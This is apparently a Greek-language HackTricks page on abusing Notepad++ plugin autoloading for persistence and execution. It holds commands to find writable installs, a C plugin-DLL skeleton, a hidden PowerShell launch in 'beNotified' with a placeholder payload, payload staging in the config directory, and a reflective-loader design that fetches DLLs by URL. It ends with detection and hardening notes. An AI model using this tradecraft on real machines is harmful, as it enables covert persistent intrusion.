# <span class="translation-source-anchor" id="notepad-plugin-autoload-persistence--execution"></span>Εμμονή και εκτέλεση μέσω αυτόματης φόρτωσης πρόσθετων του Notepad++

{{#include ../../banners/hacktricks-training.md}}

Το Notepad++ θα **φορτώνει αυτόματα κάθε DLL πρόσθετου που βρίσκεται στους υποφακέλους `plugins`** κατά την εκκίνηση. Η τοποθέτηση ενός κακόβουλου πρόσθετου σε οποιαδήποτε **εγγράψιμη εγκατάσταση του Notepad++** επιτρέπει την εκτέλεση κώδικα μέσα στο `notepad++.exe` κάθε φορά που ξεκινά ο επεξεργαστής, κάτι που μπορεί να αξιοποιηθεί για **διατήρηση πρόσβασης**, αθέατη **αρχική εκτέλεση**, ή ως **φορτωτής εντός διεργασίας** , αν ο επεξεργαστής εκκινηθεί με αυξημένα δικαιώματα.<sup>[[1]](#references)</sup>

Από το **Notepad++ 7.6+** , η αναμενόμενη διάταξη για χειροκίνητη εγκατάσταση είναι **ένας υποφάκελος ανά πρόσθετο** (`plugins\<PluginName>\<PluginName>.dll`). Στη **φορητή λειτουργία** (παρουσία του `doLocalConf.xml` δίπλα στο `notepad++.exe`), ολόκληρο το δέντρο της εφαρμογής παραμένει τοπικά σε αυτόν τον κατάλογο, μετατρέποντας συχνά αντιγραμμένα πακέτα εργαλείων διαχειριστή σε εύκολα εκμεταλλεύσιμη επιφάνεια εκτέλεσης με δικαιώματα εγγραφής από τον χρήστη.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="writable-plugin-locations"></span>Εγγράψιμες τοποθεσίες πρόσθετων

- Τυπική εγκατάσταση: `C:\Program Files\Notepad++\plugins\<PluginName>\<PluginName>.dll` (συνήθως απαιτούνται δικαιώματα διαχειριστή για εγγραφή).<sup>[[1]](#references)</sup>
- Εγγράψιμες επιλογές για χρήστες με χαμηλά δικαιώματα:<sup>[[1]](#references)</sup>
  - Χρησιμοποιήστε τη **φορητή έκδοση του Notepad++** σε φάκελο στον οποίο έχει δικαίωμα εγγραφής ο χρήστης.
  - Αντιγράψτε το `C:\Program Files\Notepad++` σε μια διαδρομή που ελέγχει ο χρήστης (π.χ. `%LOCALAPPDATA%\npp\`) και εκτελέστε από εκεί το `notepad++.exe`.
  - Αναζητήστε **πακέτα εργαλείων διαχειριστή**, αποσυμπιεσμένα αντίγραφα αρχείων zip ή εργαλειοθήκες τεχνικής υποστήριξης που περιέχουν ήδη το `doLocalConf.xml` και βρίσκονται εκτός του `Program Files`.
- Κάθε πρόσθετο έχει τον δικό του υποφάκελο κάτω από το `plugins` και φορτώνεται αυτόματα κατά την εκκίνηση· οι καταχωρίσεις του μενού εμφανίζονται στην ενότητα **Πρόσθετα**.<sup>[[2]](#references)</sup>

Γρήγορη αρχική αξιολόγηση:

```cmd
where /r C:\ notepad++.exe 2>nul
for /d %D in ("%ProgramFiles%\Notepad++" "%ProgramFiles(x86)%\Notepad++" "%LOCALAPPDATA%\*notepad*" "%USERPROFILE%\Desktop\*notepad*") do @if exist "%~fD\plugins" echo [*] %~fD
icacls "C:\Program Files\Notepad++\plugins" 2>nul
```

## <span class="translation-source-anchor" id="plugin-load-points-execution-primitives"></span>Σημεία φόρτωσης πρόσθετων (πρωτογενείς δυνατότητες εκτέλεσης)
Το Notepad++ αναμένει συγκεκριμένες **εξαγόμενες συναρτήσεις**. Όλες καλούνται κατά την αρχικοποίηση, παρέχοντας πολλαπλά σημεία εκτέλεσης:<sup>[[1]](#references)</sup>
- **`DllMain`** — εκτελείται αμέσως κατά τη φόρτωση του DLL (πρώτο σημείο εκτέλεσης).
- **`setInfo(NppData)`** — καλείται μία φορά κατά τη φόρτωση για να παρέχει λαβές του Notepad++· συνήθης θέση για την καταχώριση στοιχείων μενού.
- **`getName()`** — επιστρέφει το όνομα του πρόσθετου που εμφανίζεται στο μενού.
- **`getFuncsArray(int *nbF)`** — επιστρέφει τις εντολές του μενού· καλείται κατά την εκκίνηση ακόμη κι αν δεν περιέχει τίποτα.
- **`beNotified(SCNotification*)`** — λαμβάνει συμβάντα του Notepad++ / Scintilla (χρήσιμο για την αναβολή ωφέλιμων φορτίων μέχρι την ενέργεια του χρήστη ή κάποιο συμβάν του επεξεργαστή).
- **`messageProc(UINT, WPARAM, LPARAM)`** — χειριστής μηνυμάτων, χρήσιμος για ανταλλαγές μεγαλύτερου όγκου δεδομένων.
- **`isUnicode()`** — σημαία συμβατότητας που ελέγχεται κατά τη φόρτωση.

Οι περισσότερες εξαγόμενες συναρτήσεις μπορούν να υλοποιηθούν ως **κενά υποκατάστατα**· η εκτέλεση μπορεί να γίνει από το `DllMain` ή από οποιαδήποτε παραπάνω συνάρτηση επανάκλησης κατά την αυτόματη φόρτωση.

## <span class="translation-source-anchor" id="minimal-malicious-plugin-skeleton"></span>Ελάχιστος σκελετός κακόβουλου πρόσθετου
Μεταγλωττίστε ένα DLL με τις αναμενόμενες εξαγωγές και τοποθετήστε το στο `plugins\\MyNewPlugin\\MyNewPlugin.dll` μέσα σε έναν εγγράψιμο φάκελο του Notepad++:<sup>[[1]](#references)</sup>

```c
BOOL APIENTRY DllMain(HMODULE h, DWORD r, LPVOID) { if (r == DLL_PROCESS_ATTACH) MessageBox(NULL, TEXT("Hello from Notepad++"), TEXT("MyNewPlugin"), MB_OK); return TRUE; }
extern "C" __declspec(dllexport) void setInfo(NppData) {}
extern "C" __declspec(dllexport) const TCHAR *getName() { return TEXT("MyNewPlugin"); }
extern "C" __declspec(dllexport) FuncItem *getFuncsArray(int *nbF) { *nbF = 0; return NULL; }
extern "C" __declspec(dllexport) void beNotified(SCNotification *) {}
extern "C" __declspec(dllexport) LRESULT messageProc(UINT, WPARAM, LPARAM) { return TRUE; }
extern "C" __declspec(dllexport) BOOL isUnicode() { return TRUE; }
```

1. Δημιουργήστε το DLL (Visual Studio/MinGW).
2. Δημιουργήστε τον υποφάκελο του πρόσθετου μέσα στο `plugins` και τοποθετήστε εκεί το DLL.
3. Επανεκκινήστε το Notepad++; το DLL φορτώνεται αυτόματα, εκτελώντας το `DllMain` και τις επόμενες συναρτήσεις επανάκλησης.

## <span class="translation-source-anchor" id="low-noise-trigger-pattern-via-benotified"></span>Μοτίβο ενεργοποίησης χαμηλού θορύβου μέσω `beNotified`
Για λόγους OPSEC, πολλά ωφέλιμα φορτία **δεν** πρέπει να εκτελούνται από το `DllMain`. Ένα πιο διακριτικό μοτίβο είναι το πρόσθετο να φορτώνεται κανονικά και να εκτελείται μόνο μετά από ένα ρεαλιστικό συμβάν του επεξεργαστή, όπως η **ολοκλήρωση της εκκίνησης**, η **ενεργοποίηση ενός buffer** ή ο **πρώτος χαρακτήρας που πληκτρολογείται**.

```c
static bool fired = false;
extern "C" __declspec(dllexport) void beNotified(SCNotification *n) {
  if (fired) return;
  if (n->nmhdr.code == NPPN_READY ||
      n->nmhdr.code == NPPN_BUFFERACTIVATED ||
      n->nmhdr.code == SCN_CHARADDED) {
    fired = true;
    WinExec("powershell -w hidden -nop -c <payload>", SW_HIDE);
  }
}
```

Αυτό προσεγγίζει περισσότερο τη δημόσια επιθετική έρευνα από έναν θορυβώδη beacon του `DllMain`: το DLL εξακολουθεί να φορτώνεται αυτόματα κατά την εκκίνηση, αλλά η κακόβουλη ενέργεια καθυστερεί μέχρι το Notepad++ να φαίνεται ότι χρησιμοποιείται πραγματικά.

## <span class="translation-source-anchor" id="using-the-plugin-config-directory-as-secondary-storage"></span>Χρήση του καταλόγου ρυθμίσεων πρόσθετων ως δευτερεύοντος χώρου αποθήκευσης
Το Notepad++ παρέχει το `NPPM_GETPLUGINSCONFIGDIR`, το οποίο επιστρέφει τον **κατάλογο ρυθμίσεων πρόσθετων του τρέχοντος χρήστη**.<sup>[[3]](#references)</sup> Ένα κακόβουλο πρόσθετο μπορεί να το χρησιμοποιήσει για να διατηρεί το DLL στον δίσκο ελάχιστο, αποθηκεύοντας παράλληλα κρυπτογραφημένες ρυθμίσεις, σταδιακά φορτωμένα ωφέλιμα φορτία ή αρχεία εντολών σε μια διαδρομή που μοιάζει με τη συνηθισμένη κατάσταση των πρόσθετων.

```c
wchar_t cfg[MAX_PATH] = {0};
SendMessage(nppData._nppHandle, NPPM_GETPLUGINSCONFIGDIR, MAX_PATH, (LPARAM)cfg);
// Example result: %AppData%\Notepad++\plugins\config
```

Σε επιχειρησιακό επίπεδο, αυτό είναι χρήσιμο όταν θέλετε:
- ένα μικρό DLL εκκίνησης που φορτώνεται αυτόματα·
- εντολές ανά χρήστη χωρίς να χρειάζεται να αγγίξετε ξανά το κύριο δυαδικό αρχείο του πρόσθετου·
- να διαχωρίσετε την **αυτόματη ενεργοποίηση κατά τη φόρτωση** από το βαρύτερο δεύτερο στάδιο.

## <span class="translation-source-anchor" id="reflective-loader-plugin-pattern"></span>Μοτίβο πρόσθετου με ανακλαστικό φορτωτή
Ένα οπλοποιημένο πρόσθετο μπορεί να μετατρέψει το Notepad++ σε **ανακλαστικό φορτωτή DLL**:<sup>[[1]](#references)</sup>
- Παρουσιάστε μια ελάχιστη καταχώριση διεπαφής/μενού (π.χ. «LoadDLL»).
- Δεχτείτε μια **διαδρομή αρχείου** ή ένα **URL** για να ανακτήσετε ένα DLL ωφέλιμου φορτίου.
- Χαρτογραφήστε ανακλαστικά το DLL στην τρέχουσα διεργασία και καλέστε ένα εξαγόμενο σημείο εισόδου (π.χ. μια συνάρτηση φόρτωσης μέσα στο DLL που ανακτήθηκε).
- Πλεονέκτημα: επαναχρησιμοποιείτε μια διεργασία GUI που φαίνεται αβλαβής αντί να δημιουργείτε έναν νέο φορτωτή· το ωφέλιμο φορτίο κληρονομεί το επίπεδο ακεραιότητας του `notepad++.exe` (και τα αυξημένα δικαιώματα, όπου υπάρχουν).
- Συμβιβασμοί: η εγγραφή ενός **μη υπογεγραμμένου DLL πρόσθετου** στον δίσκο είναι θορυβώδης· μια πρακτική παραλλαγή είναι να χρησιμοποιείται το πρόσθετο που φορτώνεται αυτόματα μόνο ως stub και να διατηρείται το πραγματικό εμφύτευμα κρυπτογραφημένο/αποθηκευμένο σε άλλο σημείο.

## <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>Σημειώσεις για τον εντοπισμό και την ενίσχυση της ασφάλειας
- Αποκλείστε ή παρακολουθείτε τις **εγγραφές στους καταλόγους προσθέτων του Notepad++** (συμπεριλαμβανομένων φορητών αντιγράφων σε προφίλ χρηστών)· ενεργοποιήστε την ελεγχόμενη πρόσβαση σε φακέλους ή τη λίστα επιτρεπόμενων εφαρμογών.
- Ειδοποιείτε για **νέα DLL χωρίς ψηφιακή υπογραφή** στον κατάλογο `plugins`, αλλαγές σε φορητές εγκαταστάσεις του Notepad++ και ασυνήθιστες **διεργασίες-θυγατρικές/δραστηριότητα δικτύου** από το `notepad++.exe`.
- Καταγράψτε ως βασική γραμμή τα νόμιμα πρόσθετα και διερευνήστε κάθε νέο DLL που εξάγει τη συνήθη διεπαφή προσθέτων του Notepad++ αλλά και εκκινεί κελύφη, το PowerShell ή δικτυακά σήματα.
- Επιβάλετε την εγκατάσταση προσθέτων αποκλειστικά μέσω του **Διαχειριστή προσθέτων** και περιορίστε την εκτέλεση φορητών αντιγράφων από μη έμπιστες διαδρομές.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [TrustedSec - Πρόσθετα Notepad++: Πρόσθετο και ωφέλιμο φορτίο](https://trustedsec.com/blog/notepad-plugins-plug-and-payload)
- [2] [Εγχειρίδιο χρήστη Notepad++ - Πρόσθετα](https://npp-user-manual.org/docs/plugins/)
- [3] [Εγχειρίδιο χρήστη Notepad++ - Επικοινωνία προσθέτων](https://npp-user-manual.org/docs/plugin-communication/)

{{#include ../../banners/hacktricks-training.md}}
